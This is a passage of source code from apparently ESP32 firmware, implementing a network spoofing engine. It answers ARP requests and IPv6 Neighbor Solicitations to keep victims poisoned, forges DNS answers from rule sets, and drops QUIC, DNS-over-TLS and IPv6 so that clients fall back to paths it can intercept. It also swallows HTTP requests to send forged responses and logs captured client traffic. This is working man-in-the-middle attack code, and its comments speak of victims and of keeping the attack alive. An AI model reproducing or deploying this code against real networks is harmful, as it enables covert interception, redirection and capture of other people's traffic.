    if (!haveAnswer) haveAnswer = netspoof_dns_lookup(String(name), answer);
    if (!haveAnswer) return false;

    size_t len = wifi_build_dns_response(
        s_l4, NETSPOOF_FRAME_MAX, txid, name, answer.toString().c_str(), _dnsPinnedTtl()
    );
    if (len == 0) return false;
    if (!_txUdp6Raw(resolver6, client6, clientMac, 53, sport, s_l4, len)) return false;
    s_ipv6Answers++;
    if (bruceConfig.usbDebug) {
        Serial.printf("[NETSPOOF] IPv6 DNS %s A -> %s\n", name, answer.toString().c_str());
    }
    return true;
}

/**
 * @brief Answer a Neighbor Solicitation for an address the engine claims.
 *
 * The periodic unsolicited claim below moves an entry that already exists;
 * this is the deterministic half, the same way the ARP answer makes the IPv4
 * takeover win a cold cache. A solicitation goes to the solicited-node
 * multicast group, so it only arrives here when the station interface joined
 * that group - when it does, answering is the difference between a one-round
 * takeover and a probe timeout.
 *
 * @return true when a solicitation for a claimed address was answered
 */
static bool _handleNeighborSolicit(const uint8_t *frame, size_t total) {
    if (!_mitmFallbackGuard() || !frame) return false;
    if (total < 14 + 40 + 24) return false;
    const uint8_t *v6 = frame + 14;
    if ((v6[0] >> 4) != 6 || v6[6] != 58) return false; // ICMPv6 only
    uint16_t plen = ((uint16_t)v6[4] << 8) | v6[5];
    if (plen < 24 || 40u + plen > total - 14u) return false;
    const uint8_t *icmp = v6 + 40;
    if (icmp[0] != 135) return false; // Neighbor Solicitation
    const uint8_t *target = icmp + 8;
    const uint8_t *dstMac = frame + 6; // the asker itself, not necessarily a pair

    int n = _pairCountNow();
    for (int i = 0; i < n; i++) {
        NetSpoofPair pr;
        if (!_pairCopy(i, &pr)) continue;
        uint8_t targets[NETSPOOF_CLAIM_MAX][16];
        int claims = _claimTargets(pr.gatewayMac, targets);
        for (int k = 0; k < claims; k++) {
            if (memcmp(target, targets[k], 16) != 0) continue;
            uint8_t out[14 + 40 + 32];
            uint16_t len = _buildNaClaim(out, sizeof(out), dstMac, s_myMac, targets[k], true, false);
            if (len && _tx(out, len)) {
                s_ipv6NaSent++;
                return true;
            }
            return false;
        }
    }
    return false;
}

static err_t _nsInputHook(struct pbuf *p, struct netif *inp) {
    netif_input_fn next = s_prevInput;
    if (!p || p->tot_len < 34) return next ? next(p, inp) : ERR_OK;

    // Copy the frame into a scratch buffer: pbufs can be chained and the header
    // walk below needs contiguous bytes. One buffer per core keeps two receive
    // paths from overwriting each other.
    if (!s_scratch) return next ? next(p, inp) : ERR_OK;
    uint8_t *scratch = s_scratch + (xPortGetCoreID() & 1) * NETSPOOF_FRAME_MAX;
    uint16_t total = p->tot_len;
    if (total > NETSPOOF_FRAME_MAX) total = NETSPOOF_FRAME_MAX;
    if (pbuf_copy_partial(p, scratch, total, 0) != total) return next ? next(p, inp) : ERR_OK;

    // Never intercept our own traffic (the station's own DNS/HTTP would
    // otherwise be answered by this engine).
    if (_sameMac(scratch + 6, s_myMac)) return next ? next(p, inp) : ERR_OK;
    if (_isZeroMac(scratch + 6)) return next ? next(p, inp) : ERR_OK;

    uint16_t etherType = ((uint16_t)scratch[12] << 8) | scratch[13];

    // ARP while a pair is poisoned: answer the target's own ARP refresh with
    // this board's MAC.
    //
    // The periodic poison keeps a *cached* entry pointed at us, but the moment
    // a client decides to re-ARPs (a reconnect, a doze wake-up, an entry going
    // STALE) its request goes out and the REAL gateway answers it first - after
    // which the client bypasses the board completely. That is not theoretical:
    // one run captured 2078 poison frames and not one frame of the target's
    // traffic (dns 0/0, http 0/0), while the run right before it saw 13 DNS and
    // 7 HTTP requests. Answering the request is what makes the takeover
    // deterministic instead of a race with the router.
    if (etherType == 0x0806 && total >= 42) {
        const uint8_t *arp = scratch + 14;
        uint16_t opcode = ((uint16_t)arp[6] << 8) | arp[7];
        if (opcode == ARP_OP_REQUEST && arp[4] == 6 && arp[5] == 4) {
            const uint8_t *senderMac = arp + 8;
            const uint8_t *senderIp = arp + 14;
            const uint8_t *askedIp = arp + 24;
            int n = _pairCountNow();
            for (int i = 0; i < n; i++) {
                NetSpoofPair pr;
                if (!_pairCopy(i, &pr)) continue;
                uint32_t sIp, aIp;
                memcpy(&sIp, senderIp, 4);
                memcpy(&aIp, askedIp, 4);
                uint8_t replyIp[4];
                bool hit = false;
                if (sIp == (uint32_t)pr.target && aIp == (uint32_t)pr.gateway) {
                    uint32_t g = (uint32_t)pr.gateway;
                    memcpy(replyIp, &g, 4);
                    hit = true;
                } else if (sIp == (uint32_t)pr.gateway && aIp == (uint32_t)pr.target) {
                    uint32_t t = (uint32_t)pr.target;
                    memcpy(replyIp, &t, 4);
                    hit = true;
                }
                if (!hit) continue;
                // Tell the asker that the address it wants is this board.
                _sendArp(senderMac, s_myMac, replyIp, senderMac, senderIp, ARP_OP_REPLY, 1);
                pbuf_free(p);
                return ERR_OK;
            }
        }
    }

    // IPv6 cannot be intercepted at all: DNS answers and the TLS endpoint live on
    // IPv4. The RA in _buildRaRetire() asks the client to retire its IPv6 router
    // and resolver, but that is advisory - a cached route, a stale advertisement
    // or a DHCPv6 resolver keeps the client on IPv6, and every one of those flows
    // bypasses this hook. While a guard is armed, drop the victim's IPv6 outright
    // so the fallback is unconditional instead of a hope. Our own frames were
    // already excluded above by source MAC, and the RA is TX, so it is unaffected.
    if (etherType == 0x86DD) {
        // Learn the resolvers the gateway advertises before the guard drops the
        // frame; the retire RA names exactly these addresses with lifetime 0.
        _ipv6ClaimLearn(scratch + 14, total > 14 ? total - 14 : 0);
        // A solicitation for a router address this engine claims is answered
        // outright - the IPv6 counterpart of the ARP answer above, so a client
        // that re-probes gets the board's MAC instead of racing the router.
        if (_handleNeighborSolicit(scratch, total)) {
            pbuf_free(p);
            return ERR_OK;
        }
        // 1.6 item 1: answer the victim's DNS over IPv6 instead of only
        // counting it. A phone whose resolver is IPv6-only never reaches the
        // IPv4 answer path, so without this the rule set is invisible to it.
        if (_handleIpv6Dns(scratch, total)) {
            pbuf_free(p);
            return ERR_OK;
        }
        // Whatever was not answerable (no rule, no A record, an extension
        // header) is still recorded before the guard drops the frame.
        _ipv6DnsNote(scratch + 14, total > 14 ? total - 14 : 0);
        if (_mitmFallbackGuard()) {
            s_ipv6Dropped++;
            pbuf_free(p);
            return ERR_OK;
        }
        return next ? next(p, inp) : ERR_OK;
    }
    if (etherType != 0x0800) return next ? next(p, inp) : ERR_OK; // IPv4 only

    const uint8_t *ip = scratch + 14;
    if ((ip[0] >> 4) != 4) return next ? next(p, inp) : ERR_OK;
    uint8_t ihl = (uint8_t)((ip[0] & 0x0F) * 4);
    if (ihl < 20 || 14u + ihl + 8u > total) return next ? next(p, inp) : ERR_OK;

    uint32_t srcIp, dstIp;
    memcpy(&srcIp, ip + 12, 4);
    memcpy(&dstIp, ip + 16, 4);

    uint8_t proto = ip[9];
    if (proto != 17 && proto != 6) {
        // ICMP and friends: bridge them while forwarding, so a poisoned victim
        // can still ping and run a path-MTU probe (both are used by the OS
        // connectivity checks). Without this the ping simply timed out.
        if (s_forwardActive && _bridgeFrame(scratch, total, srcIp, dstIp)) {
            pbuf_free(p);
            return ERR_OK;
        }
        return next ? next(p, inp) : ERR_OK;
    }

    // Recon: a payload that only wants to see the traffic. Nothing is answered,
    // nothing is swallowed - the frame is recorded and then bridged (the poison
    // put the gateway's path through this board), so the client's requests and
    // its internet both stay exactly as they were.
    if (s_observe) {
        _observeFrame(scratch, total, ihl, proto, srcIp, dstIp);
        if (s_forwardActive && _bridgeFrame(scratch, total, srcIp, dstIp)) {
            pbuf_free(p);
            return ERR_OK;
        }
        return next ? next(p, inp) : ERR_OK;
    }

    const uint8_t *l4 = ip + ihl;
    uint16_t srcPort = ((uint16_t)l4[0] << 8) | l4[1];
    uint16_t dstPort = ((uint16_t)l4[2] << 8) | l4[3];
    const uint8_t *payload = NULL;
    uint16_t payloadLen = 0;   // on-wire payload length (ack math)
    uint16_t capturedLen = 0;  // bytes actually present in this frame (parsing)
    uint32_t seq = 0, ack = 0;
    uint8_t flags = 0;
    uint8_t kind = 0;

    if (proto == 17) {
        // QUIC (UDP/443) and DNS-over-QUIC (UDP/853) are encrypted and never
        // reach the HTTP/TLS interceptor. While the engine is running the
        // victim has no real internet path anyway, so dropping them makes the
        // client fall back to TCP (TLS to the board) instead of silently
        // bypassing the redirect. The board's own traffic is already excluded
        // above by the source MAC.
        if ((dstPort == 443 || dstPort == 853) && _mitmFallbackGuard()) {
            // Say "no listener" instead of blackholing the datagram: that is
            // what makes the client retry over TCP immediately rather than wait
            // for its QUIC blackhole timer (and some media apps never retry at
            // all after a silent drop).
            uint16_t ipTotal = ((uint16_t)ip[2] << 8) | ip[3];
            _sendIcmpPortUnreachable(scratch + 6, srcIp, ip, ihl, ipTotal);
            s_quicDropped++;
            pbuf_free(p);
            return ERR_OK;
        }
        // Not DNS, or DNS nobody in this engine answers: bridge it when
 // forwarding is on (NTP, DHCP renewals, game traffic,...).
        if ((dstPort != 53 || !s_dnsActive) && _bridgeFrame(scratch, total, srcIp, dstIp)) {
            pbuf_free(p);
            return ERR_OK;
        }
        if (dstPort != 53) return next ? next(p, inp) : ERR_OK;
        uint16_t udpLen = ((uint16_t)l4[4] << 8) | l4[5];
        if (udpLen < 8 || (uint16_t)(ihl + udpLen) > (uint16_t)(total - 14)) {
            return next ? next(p, inp) : ERR_OK;
        }
        payload = l4 + 8;
        payloadLen = (uint16_t)(udpLen - 8);
        capturedLen = payloadLen;
        kind = 0;
    } else {
        // HTTPS is terminated by the local secure server, not by forged frames.
        // A connection addressed to this board on the TLS port must reach lwIP
        // so httpd_ssl can accept it; if the hook swallowed the SYN the
        // handshake would never happen.
        if (dstPort == NETSPOOF_HTTPS_PORT && dstIp == (uint32_t)WiFi.localIP()) {
            return next ? next(p, inp) : ERR_OK;
        }

        // Remember who is behind an address when it opens a connection to the
        // board itself: the TLS endpoint works through lwIP, which has no MAC,
        // and marking a redirected client depends on the IP -> MAC map.
        if (dstIp == (uint32_t)WiFi.localIP() && (l4[13] & 0x02)) _fwdLearn(srcIp, scratch + 6);

        // DNS-over-TLS (TCP/853) is blocked while the engine runs: it would
        // resolve names behind this engine's back. Dropping it makes Android's
        // Private DNS and DoT clients fall back to the plain resolver.
        if (dstPort == 853 && _mitmFallbackGuard()) {
            // Android's Private DNS and any DoT client would resolve behind this
            // engine's back; dropping the connection makes them fall back to the
            // plain resolver, which is the one being intercepted.
            s_dotDropped++;
            pbuf_free(p);
            return ERR_OK;
        }

        uint8_t dataOff = (uint8_t)((l4[12] >> 4) * 4);
        if (dataOff < 20 || 14u + ihl + dataOff > total) return next ? next(p, inp) : ERR_OK;
        // Host order: _handleHttp() adds to these and _put32() writes host order.
        seq = _rd32(l4 + 4);
        ack = _rd32(l4 + 8);
        flags = l4[13];
        payload = l4 + dataOff;

        // The TCP payload length comes from the IP header, not from the frame
        // length. An ethernet frame is padded to 60 bytes, so a bare 40-byte
        // ACK arrives with six padding bytes after the TCP header. Deriving the
        // length from the frame made every such ACK look like a 6-byte data
        // segment of "another protocol" and the engine reset the connection
        // before the request was ever sent. IPv4's total length excludes the
        // padding and is the only correct source.
        uint16_t ipTotal = ((uint16_t)ip[2] << 8) | ip[3];
        if (ipTotal < ihl) return next ? next(p, inp) : ERR_OK;
        uint16_t frameLen = (uint16_t)(total - 14 - ihl - dataOff);
        payloadLen = ipTotal > (uint16_t)(ihl + dataOff) ? (uint16_t)(ipTotal - ihl - dataOff) : 0;
        uint16_t copyLen = payloadLen < frameLen ? payloadLen : frameLen;
        if (copyLen > NETSPOOF_HOOK_COPY) copyLen = NETSPOOF_HOOK_COPY;
        capturedLen = copyLen;

        // A reset belongs to a real connection once traffic is bridged: it has
        // to reach the other end, never be consumed here.
        if (s_forwardActive && (flags & 0x04) && _bridgeFrame(scratch, total, srcIp, dstIp)) {
            pbuf_free(p);
            return ERR_OK;
        }

        // Never answer a reset with a reset: a client that already gave up on
        // the flow (or a stray RST from the network) is consumed so the engine
        // cannot start an RST ping-pong with it.
        if (s_httpActive || s_httpsActive) {
            if (flags & 0x04) {
                pbuf_free(p);
                return ERR_OK;
            }
        }

        // Any TCP port is a candidate: a bare SYN is answered so the client can
        // send its request even when the site is an admin panel on 8000, 8888,
        // etc. The first data segment decides what the flow is.
        if (payloadLen == 0 && (flags & 0x02) && !(flags & 0x10)) {
            kind = 2; // SYN
        } else if (copyLen >= 5 && payload[0] == 0x16 && payload[1] == 0x03) {
            kind = 3; // TLS ClientHello to an address we cannot terminate here
        } else if (copyLen >= 4 && _looksHttp((const char *)payload, copyLen)) {
            kind = 1; // plaintext HTTP request, on any port
        } else if (payloadLen > 0) {
            kind = 4; // another TCP protocol: reset it instead of hanging
        } else {
            kind = 0; // bare ACK / FIN of a flow this board is not answering
        }

        // Bridge everything this board does not answer itself - a SYN, a TLS
        // handshake to a real server, another TCP protocol, a bare ACK or FIN.
        // This has to happen *after* the classification above: while it was the
        // last arm of that chain, every SYN/TLS/other frame had already matched
        // an earlier arm and was queued instead of bridged, so the client lost
        // its internet the moment the poison went up. Only a plaintext HTTP
        // request (kind 1) stays here; a DoH ClientHello is reset on purpose so
        // the browser falls back to the system resolver.
        bool bridgedFlow = kind == 1 && _flowBridged(srcIp, dstIp, srcPort, dstPort);
        bool ownFlow = kind == 2 && s_httpActive && _plainHttpPort(dstPort); // answered here, not bridged
        if (s_forwardActive && !ownFlow && (kind != 1 || bridgedFlow) &&
            !(kind == 3 && _tlsLooksLikeDoh(payload, capturedLen)) &&
            _bridgeFrame(scratch, total, srcIp, dstIp)) {
            // Remember a bridged handshake: the payload of this flow must go the
            // same way, or the client ends up with half a connection.
            if (kind == 2) _flowMark(srcIp, dstIp, srcPort, dstPort);
            pbuf_free(p);
            return ERR_OK;
        }

        if (kind == 0 && (s_httpActive || s_httpsActive)) {
            // The bare ACK (or FIN/RST) that completes a connection this hook
            // answered. Passing it to lwIP makes the stack see a segment for a
            // socket it never opened and reply with a RST - which kills the
            // forged HTTP response before the client reads it. This matters
            // most now that a redirect points DNS at the board itself. The
            // victim's TCP state is the only state this connection has, so the
            // packet is consumed here.
            //
            // EXCEPT when this flow was bridged: then the ACK belongs to the
            // real server and swallowing it stalls every forwarded TCP
            // connection. That is why HTTPS to a real site failed while
            // forwarding was on - the handshake completed, the final ACK never
            // left, and the server kept retransmitting its SYN-ACK. Both
            // directions are checked because the server's own ACKs arrive from
            // the gateway side of the poison.
            if (s_forwardActive &&
                (_flowBridged(srcIp, dstIp, srcPort, dstPort) ||
                 _flowBridged(dstIp, srcIp, dstPort, srcPort)) &&
                _bridgeFrame(scratch, total, srcIp, dstIp)) {
                pbuf_free(p);
                return ERR_OK;
            }
            pbuf_free(p);
            return ERR_OK;
        }
        if (kind == 0) return next ? next(p, inp) : ERR_OK;
    }
    if (!payloadLen && kind != 2) return next ? next(p, inp) : ERR_OK;

#if NETSPOOF_TRACE
    if (dstPort == 80 || srcPort == 80) {
        Serial.printf(
            "[NSTRACE] rx %u->%u fl=%02X len=%u seq=%lu ack=%lu kind=%u\n", srcPort, dstPort, flags,
            payloadLen, (unsigned long)seq, (unsigned long)ack, kind
        );
    }
#endif

    // Cheap filter so the slot pool is not wasted on unrelated traffic.
    if (kind == 2 || kind == 3 || kind == 4) {
        // The SYN is answered from its headers; TLS and other TCP are handled
        // in the service task (SNI logging + reset).
    } else if (kind == 0) {
        uint16_t txid;
        char name[80];
        uint16_t qtype, qclass;
        if (!_dnsQuestion(payload, payloadLen, &txid, name, sizeof(name), &qtype, &qclass)) {
            return next ? next(p, inp) : ERR_OK;
        }
    }

    NetSpoofSlot *slot = _slotClaim();
#if NETSPOOF_TRACE
    if (!slot && (dstPort == 80 || srcPort == 80)) Serial.println("[NSTRACE] slot pool busy -> lwIP");
#endif
    if (!slot) return next ? next(p, inp) : ERR_OK; // pool busy: let it through

    memcpy(slot->clientMac, scratch + 6, 6);
    slot->kind = kind;
    slot->srcIp = srcIp;
    slot->dstIp = dstIp;
    slot->srcPort = srcPort;
    slot->dstPort = dstPort;
    slot->seq = seq;
    slot->ack = ack;
    slot->flags = flags;
    slot->payloadLen = payloadLen; // on-wire length: the ACK math needs all of it
    // Only the captured bytes are parsed, so a request larger than the hook copy
    // still gets the right ACK number while its body is truncated.
    slot->copyLen = payloadLen < NETSPOOF_HOOK_COPY ? payloadLen : NETSPOOF_HOOK_COPY;
    if (slot->copyLen > capturedLen) slot->copyLen = capturedLen;
    memcpy(slot->data, payload, slot->copyLen);
    _slotPublish(slot);

    // Swallowed on purpose: this board answers the request itself, so the real
    // host must not see it. Nothing is forwarded either way (the ESP cannot
    // route). NOTE: a netif input handler owns the pbuf, so a swallowed frame
    // has to be released here - returning ERR_OK does not free it, and leaking
    // a pbuf per intercepted request would empty the RX pool.
    pbuf_free(p);
    return ERR_OK;
}

static void _hookInstall() {
    if (s_hookedNetif) return;
    if (!_buffersEnsure()) {
        Serial.println("[NETSPOOF] hook buffers unavailable");
        return;
    }
    // Every forged frame is sent with s_myMac as its source. The ARP paths set
    // it, but a headless start that has no ARP pair yet used to leave it zero:
    // the AP then dropped each SYN-ACK/response and the client timed out while
    // the engine reported itself armed. Refresh it whenever the hook goes in.
    esp_wifi_get_mac(WIFI_IF_STA, s_myMac);
    struct netif *iface = _staNetif();
    if (!iface) return;
    s_prevInput = iface->input;
    s_hookedNetif = iface;
    iface->input = _nsInputHook;
    Serial.println("[NETSPOOF] L2 hook installed");
}

static void _hookUninstall() {
    if (s_hookedNetif) {
        // Only restore when we are still the installed handler, so a hook owned
        // by another module (NetCut) is never clobbered.
        if (s_hookedNetif->input == _nsInputHook) s_hookedNetif->input = s_prevInput;
        s_hookedNetif = NULL;
        s_prevInput = NULL;
        Serial.println("[NETSPOOF] L2 hook removed");
    }
}

bool netspoof_hook_installed() { return s_hookedNetif != NULL; }

// ===========================================================================
// 6. Answering: DNS replies and HTTP responses
// ===========================================================================

/**
 * @brief Send a UDP datagram in a plain ethernet frame on the station link.
 *
 * @param dstMac station to deliver to
 * @param srcIp/dstIp wire-order addresses (the source is spoofed, e.g. the DNS
 *        server the client asked)
 */
static bool _txUdpRaw(
    const uint8_t dstMac[6], uint32_t srcIp, uint32_t dstIp, uint16_t srcPort, uint16_t dstPort,
    const uint8_t *payload, size_t payloadLen
) {
    size_t l4Len = 8 + payloadLen;
    if (!s_l4 || 20 + l4Len > NETSPOOF_FRAME_MAX) return false;

    uint8_t *ip = s_l4;
    ip[0] = 0x45;
    ip[1] = 0x00;
    _put16(ip + 2, (uint16_t)(20 + l4Len));
    _put16(ip + 4, ++s_ipId);
    _put16(ip + 6, 0x0000);
    ip[8] = 64;
    ip[9] = 17;
    _put16(ip + 10, 0);
    // srcIp/dstIp hold wire-order bytes (they were memcpy'd off the received header),
    // which is also what the checksum pseudo-header sums. They must go back on the
    // wire with memcpy: _put32() writes big-endian from a *host-order* value, so on
    // this little-endian part it would byte-reverse the addresses and every client
    // would silently drop the forged packet at the IP layer.
    memcpy(ip + 12, &srcIp, 4);
    memcpy(ip + 16, &dstIp, 4);
    _put16(ip + 10, _finish16(_sum16(ip, 20, 0)));

    uint8_t *udp = ip + 20;
    _put16(udp, srcPort);
    _put16(udp + 2, dstPort);
    _put16(udp + 4, (uint16_t)l4Len);
    _put16(udp + 6, 0);
    memcpy(udp + 8, payload, payloadLen);

    uint32_t acc = _sum16((const uint8_t *)&srcIp, 4, 0);
    acc = _sum16((const uint8_t *)&dstIp, 4, acc);
    acc += 17;
    acc += (uint16_t)l4Len;
    acc = _sum16(udp, l4Len, acc);
    uint16_t sum = _finish16(acc);
    _put16(udp + 6, sum == 0 ? 0xFFFF : sum);

    return _txEth(dstMac, s_myMac, 0x0800, ip, 20 + l4Len);
}

/// Send a TCP segment carrying @p payload as data from @p srcIp to the station.
static bool _txTcpRaw(
    const uint8_t dstMac[6], uint32_t srcIp, uint32_t dstIp, uint16_t srcPort, uint16_t dstPort,
    uint32_t seq, uint32_t ack, uint8_t flags, const uint8_t *payload, size_t payloadLen
) {
    size_t l4Len = 20 + payloadLen;
    if (!s_l4 || 20 + l4Len > NETSPOOF_FRAME_MAX) return false;

    uint8_t *ip = s_l4;
    ip[0] = 0x45;
    ip[1] = 0x00;
    _put16(ip + 2, (uint16_t)(20 + l4Len));
    _put16(ip + 4, ++s_ipId);
    _put16(ip + 6, 0x4000); // don't fragment
    ip[8] = 64;
    ip[9] = 6;
    _put16(ip + 10, 0);
    // srcIp/dstIp hold wire-order bytes (they were memcpy'd off the received header),
    // which is also what the checksum pseudo-header sums. They must go back on the
    // wire with memcpy: _put32() writes big-endian from a *host-order* value, so on
    // this little-endian part it would byte-reverse the addresses and every client
    // would silently drop the forged packet at the IP layer.
    memcpy(ip + 12, &srcIp, 4);
    memcpy(ip + 16, &dstIp, 4);
    _put16(ip + 10, _finish16(_sum16(ip, 20, 0)));

    uint8_t *tcp = ip + 20;
    _put16(tcp, srcPort);
    _put16(tcp + 2, dstPort);
    _put32(tcp + 4, seq); // host-order values, big-endian on the wire
    _put32(tcp + 8, ack);
    tcp[12] = 0x50;
    tcp[13] = flags;
    _put16(tcp + 14, 64240);
    _put16(tcp + 16, 0);
    _put16(tcp + 18, 0);
    if (payloadLen) memcpy(tcp + 20, payload, payloadLen);

    uint32_t acc = _sum16((const uint8_t *)&srcIp, 4, 0);
    acc = _sum16((const uint8_t *)&dstIp, 4, acc);
    acc += 6;
    acc += (uint16_t)l4Len;
    acc = _sum16(tcp, l4Len, acc);
    _put16(tcp + 16, _finish16(acc));

    bool ok = _txEth(dstMac, s_myMac, 0x0800, ip, 20 + l4Len);
#if NETSPOOF_TRACE
    if (srcPort == 80 || dstPort == 80) {
        Serial.printf(
            "[NSTRACE] tx %u->%u fl=%02X seq=%lu ack=%lu len=%u ok=%d\n", srcPort, dstPort, flags,
            (unsigned long)seq, (unsigned long)ack, (unsigned)payloadLen, (int)ok
        );
    }
#endif
    return ok;
}

/**
 * @brief Push one capture into the ring.
 *
 * Called from the service task or the HTTPS server task, never from the
 * receive hook. @p clientIpWire is the address in network byte order, the same
 * form the hook copies off the IP header.
 */
static void _capturePushEx(
    uint8_t kind, uint32_t clientIpWire, const char *clientMac, const char *method, const char *host,
    const char *path, const char *data, uint8_t action
) {
    _lock();
    NetSpoofCapture *ring = s_captures();
    if (ring == nullptr) { // no 4 KB anywhere: lose the capture, not the attack
        _unlock();
        return;
    }
    if (s_captureCount == NETSPOOF_MAX_CAPTURES) s_captureCount = NETSPOOF_MAX_CAPTURES - 1;
    for (int i = s_captureCount; i > 0; i--) ring[i] = ring[i - 1];
    NetSpoofCapture &c = ring[0];
    memset(&c, 0, sizeof(c));
    c.ts = millis();
    c.kind = kind;
    c.action = action;
    c.clientIp = IPAddress(clientIpWire);
    if (clientMac) strncpy(c.clientMac, clientMac, sizeof(c.clientMac) - 1);
    if (method) strncpy(c.method, method, sizeof(c.method) - 1);
    if (host) strncpy(c.host, host, sizeof(c.host) - 1);
    if (path) strncpy(c.path, path, sizeof(c.path) - 1);
    if (data) {
        size_t n = 0;
        while (data[n] && n < NETSPOOF_CAPTURE_PAYLOAD - 1) n++;
        for (size_t i = 0; i < n; i++) {
            char ch = data[i];
            c.data[i] = (ch >= 32 && ch < 127) ? ch : '.';
        }
    }
    s_captureCount++;
    s_captureTotal++;
    _unlock();
}

/// Push a capture from a queued L2 slot (DNS or plaintext HTTP).
static void _capturePush(const NetSpoofSlot *slot, const char *method, const char *host, const char *path, uint8_t action) {
    String m = _macStr(slot->clientMac);
    char snippet[NETSPOOF_CAPTURE_PAYLOAD];
    size_t n = slot->copyLen < sizeof(snippet) - 1 ? slot->copyLen : sizeof(snippet) - 1;
    for (size_t i = 0; i < n; i++) {
        char ch = (char)slot->data[i];
        snippet[i] = (ch >= 32 && ch < 127) ? ch : '.';
    }
    snippet[n] = '\0';
    _capturePushEx(slot->kind, slot->srcIp, m.c_str(), method, host, path, snippet, action);
}

 // -- DNS rules ------------------------------------------------------------

static bool _dnsRuleMatch(const NetSpoofRule &r, const String &name) {
    if (r.wildcard) return true;
    if (r.match.length() == 0) return false;
    if (name.equalsIgnoreCase(r.match)) return true;
    String suffix = "." + r.match;
    if (name.length() > suffix.length() &&
        name.substring(name.length() - suffix.length()).equalsIgnoreCase(suffix)) {
        return true;
    }
    // "*.example.com" also matches example.com itself
    if (r.match.startsWith("*.")) {
        String bare = r.match.substring(2);
        if (name.equalsIgnoreCase(bare)) return true;
        String s2 = "." + bare;
        if (name.length() > s2.length() &&
            name.substring(name.length() - s2.length()).equalsIgnoreCase(s2)) {
            return true;
        }
    }
    return false;
}

/// True when @p value is one of the symbolic DNS answers rather than an IPv4.
static bool _dnsValueIsToken(const String &value) {
    String v = value;
    v.trim();
    return v.equalsIgnoreCase("gateway") || v.equalsIgnoreCase("gw") || v.equalsIgnoreCase("this") ||
           v.equalsIgnoreCase("board");
}

///
/// Resolve a rule value: an IPv4 literal, `gateway` (this network's router) or
/// `this` (the board's station address).
///
/// The tokens are resolved per query, not when the rule is added, so a payload
/// can be loaded while the station is down and still answer correctly once it
/// joins - `dns * gateway` is the usual payload line and the gateway does not
/// exist yet at load time.
static bool _dnsValueIp(const String &value, IPAddress &ip) {
    String v = value;
    v.trim();
    if (v.equalsIgnoreCase("gateway") || v.equalsIgnoreCase("gw")) {
        uint8_t mac[6];
        return netspoof_gateway_info(ip, mac);
    }
    if (v.equalsIgnoreCase("this") || v.equalsIgnoreCase("board")) {
        if (WiFi.isConnected()) {
            ip = WiFi.localIP();
            return true;
        }
        // No station link: a `.ucmitm` payload answers with its twin (`dns *
        // this`) and the twin's AP address is the only address its clients can
        // reach, so that is what `this` means there. 0.0.0.0 means no AP is up.
        IPAddress ap = WiFi.softAPIP();
        if ((uint32_t)ap == 0) return false;
        ip = ap;
        return true;
    }
    return ip.fromString(v.c_str());
}

bool netspoof_dns_lookup(const String &name, IPAddress &ip) {
    _ensure_mutex();
    _lock();
    int hit = -1;
    for (int i = 0; i < s_dnsRuleCount && hit < 0; i++) {
        if (_dnsRuleMatch(s_dnsRules[i], name)) hit = i;
    }
    String value = hit >= 0 ? s_dnsRules[hit].value : String();
    if (hit >= 0) s_dnsRules[hit].hits++;
    _unlock();
    if (hit < 0) return false;
    return _dnsValueIp(value, ip);
}

/// Byte offset just past the question section of a DNS query (0 when invalid).
static size_t _dnsQuestionEnd(const uint8_t *dns, size_t len) {
    if (len < 12) return 0;
    size_t pos = 12;
    while (pos < len) {
        uint8_t label = dns[pos++];
        if (label == 0) break;
        if ((label & 0xC0) == 0xC0) return 0; // compression is invalid in a question
        if (pos + label > len) return 0;
        pos += label;
    }
    if (pos + 4 > len) return 0;
    return pos + 4;
}

/**
 * @brief Answer a DNS query with NOERROR and no records.
 *
 * Used for AAAA (28), SVCB (64) and HTTPS (65) lookups. A dual-stack client
 * that gets a real AAAA answer will use IPv6, which this engine cannot poison;
 * a real HTTPS RR lets it try HTTP/3 over QUIC, which it also cannot intercept.
 * An empty answer makes both fall back to the IPv4/TCP path, which the engine
 * does control. The header and question are copied from the query so the client
 * matches it to its transaction.
 */
static bool _sendEmptyDns(NetSpoofSlot *slot, size_t qEnd) {
    uint8_t out[512];
    if (qEnd < 12 || qEnd > sizeof(out) || qEnd > slot->copyLen) return false;
    memcpy(out, slot->data, qEnd);
    out[2] = 0x81; // QR=1, RD=1
    out[3] = 0x80; // RA=1, RCODE=0
    out[4] = 0;
    out[5] = 1; // QDCOUNT
    out[6] = 0;
    out[7] = 0; // ANCOUNT
    out[8] = 0;
    out[9] = 0; // NSCOUNT
    out[10] = 0;
    out[11] = 0; // ARCOUNT
    return _txUdpRaw(slot->clientMac, slot->dstIp, slot->srcIp, 53, slot->srcPort, out, qEnd);
}

/// Handle one queued DNS query: match a rule and answer it.
/// True when a name must keep resolving for real while everything else is
/// pinned to the board (the hosts a redirect points at).
static bool _dnsPassMatch(const String &name) {
    if (s_passCount == 0) return false;
    String q = name;
    q.toLowerCase();
    for (int i = 0; i < s_passCount; i++) {
        String h = s_passHosts[i];
        if (h.length() == 0) continue;
        if (q == h) return true;
        if (q.length() > h.length() && q.endsWith(h) && q[q.length() - h.length() - 1] == '.') return true;
    }
    return false;
}

/// Resolve a name through the station's own resolver, cached for two minutes
/// (negative results too, so a dead name is not retried on every query).
///
/// Runs in the service task and blocks; only names that must stay reachable take
/// this path, and the answer is reused for every client asking the same name.
static bool _resolveUpstream(const String &name, IPAddress &out) {
    struct Entry {
        String name;
        IPAddress ip;
        uint32_t ts;
    };
    static Entry cache[4];
    uint32_t now = millis();
    for (int i = 0; i < 4; i++) {
        if (cache[i].name.length() && cache[i].name.equalsIgnoreCase(name) &&
            (now - cache[i].ts) < 120000UL) {
            if ((uint32_t)cache[i].ip == 0) return false;
            out = cache[i].ip;
            return true;
        }
    }
    IPAddress ip;
    // No timeout overload on this core; the blocking resolve is why the answer
    // is cached and only names that must stay reachable take this path.
    bool ok = WiFi.hostByName(name.c_str(), ip) == 1;
    for (int i = 3; i > 0; i--) cache[i] = cache[i - 1];
    cache[0].name = name;
    cache[0].ip = ok ? ip : IPAddress((uint32_t)0);
    cache[0].ts = now;
    out = ip;
    return ok;
}

/// Minimal DNS answer carrying an RCODE and no records (NXDOMAIN etc.).
static bool _sendDnsStatus(NetSpoofSlot *slot, size_t qEnd, uint16_t txid, uint8_t rcode) {
    size_t qlen = (qEnd > 12 && qEnd <= NETSPOOF_HOOK_COPY) ? qEnd - 12 : 0;
    if (!s_l4b || 12 + qlen > NETSPOOF_FRAME_MAX) return false;
    uint8_t *d = s_l4b;
    memset(d, 0, 12 + qlen);
    d[0] = (uint8_t)(txid >> 8);
    d[1] = (uint8_t)(txid & 0xFF);
    d[2] = 0x81;                            // QR + RD
